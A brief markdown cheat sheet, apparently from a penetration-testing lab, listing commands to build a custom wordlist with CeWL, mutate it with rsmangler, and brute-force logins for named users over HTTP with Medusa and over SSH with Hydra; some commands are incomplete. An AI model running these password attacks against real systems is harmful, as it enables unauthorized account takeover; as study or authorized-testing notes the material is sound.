## Notes



#### Create Custom Wordlist With CEWL

* `cewl -w filename.txt -d 0 -`

#### Using RSMANGLER
* `cat devin.txt | rsmangler -y -T -m 9 -x 12 -d -f -> devin_pass.txt`

#### Using Medusa

* `medusa -h IP ADDRESS -u dpaden -P paden_pass.txt -M http`

#### Using Hydra

* `hydra - devin.paden -P paden_pass.txt -f IP ADDRESS ssh`